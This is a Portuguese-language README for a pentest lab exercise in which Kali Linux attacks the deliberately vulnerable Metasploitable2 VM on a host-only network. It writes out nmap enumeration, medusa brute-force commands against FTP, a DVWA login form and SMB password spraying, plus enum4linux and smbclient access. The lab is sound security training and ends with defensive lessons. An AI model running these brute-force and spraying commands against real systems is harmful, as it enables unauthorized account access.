# Laboratório de Pentest — Kali Linux & Metasploitable2

Projeto prático de simulação de ataques em um ambiente controlado, usando **Kali Linux** como máquina atacante e **Metasploitable2** como alvo vulnerável.

> ⚠️ **Aviso:** o Metasploitable2 é uma distribuição propositalmente insegura, criada para fins de teste e aprendizado. Todo o laboratório foi executado em um ambiente controlado (rede *host-only*), sem afetar sistemas reais.

## 🧰 Ambiente

- **VirtualBox** com duas VMs em rede interna (*host-only*)
- **Kali Linux** (máquina atacante)
- **Metasploitable2** (máquina alvo)

## 1. Configuração do ambiente

Instalação do VirtualBox, criação da máquina virtual e instalação do Kali Linux e do Metasploitable2, com configuração de rede *host-only*.

Acesso a ambos os sistemas com as credenciais padrão e verificação do IP:

```bash
ip a
# 192.168.56.101/24
```

![Configuração inicial](1_configuracaoinicial.jpg)
![Configuração do hypervisor](1.1_config_hypervisorlaunchtype.jpg)

## 2. Execução dos ataques simulados

### 2.1 Força bruta em FTP

Teste de conectividade com o alvo:

```bash
ping -c 3 192.168.56.101
```

![Acesso via terminal / ping](2_acessoterminalping.jpg)

**Enumeração de serviços** com Nmap:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
> Varre as portas 21, 22, 80, 445 e 139 — comuns para FTP, SSH, HTTP e SMB. O parâmetro `-sV` tenta identificar a versão do serviço em cada porta.

![Resultado do Nmap](2.1_comandonmap.jpg)

**Criação das wordlists** de usuários e senhas:

```bash
echo -e "user\nmsfadmin\naadmin\nroot" > users.txt
echo -e "user\nmsfadmin\naadmin\nroot" > pass.txt
```

![Criação de usuários e senhas](2.2_criacaodeusuariosesenhas.jpg)

**Ataque de força bruta** com Medusa:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

![Execução do Medusa](2.3_comandomedusa.jpg)

Login e senha identificados com sucesso:

![Login e senha descobertos](2.4_loginesenhadescoberto.jpg)

### 2.2 Automação de tentativas em formulário web (DVWA)

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

![Tentativa de login no DVWA](2.5_comandomedusaDVWA.jpg)

### 2.3 Password spraying em SMB com enumeração de usuários

Enumeração de usuários e serviços:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

![Enumeração com enum4linux](2.6_comandoenum4linux.jpg)

Ataque de password spraying:

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

![Execução do ataque SMB](2.7_comandomedusa.jpg)

Verificação do acesso obtido como administrador:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

![Acesso confirmado via SMB](2.8_comandosmbtentativasucess.jpg)

## ✅ Conclusão

O laboratório demonstrou, em ambiente controlado, como falhas de configuração (senhas fracas, serviços expostos e falta de políticas de bloqueio) podem ser exploradas por meio de força bruta e enumeração — reforçando a importância de boas práticas como senhas fortes, MFA e hardening de serviços.
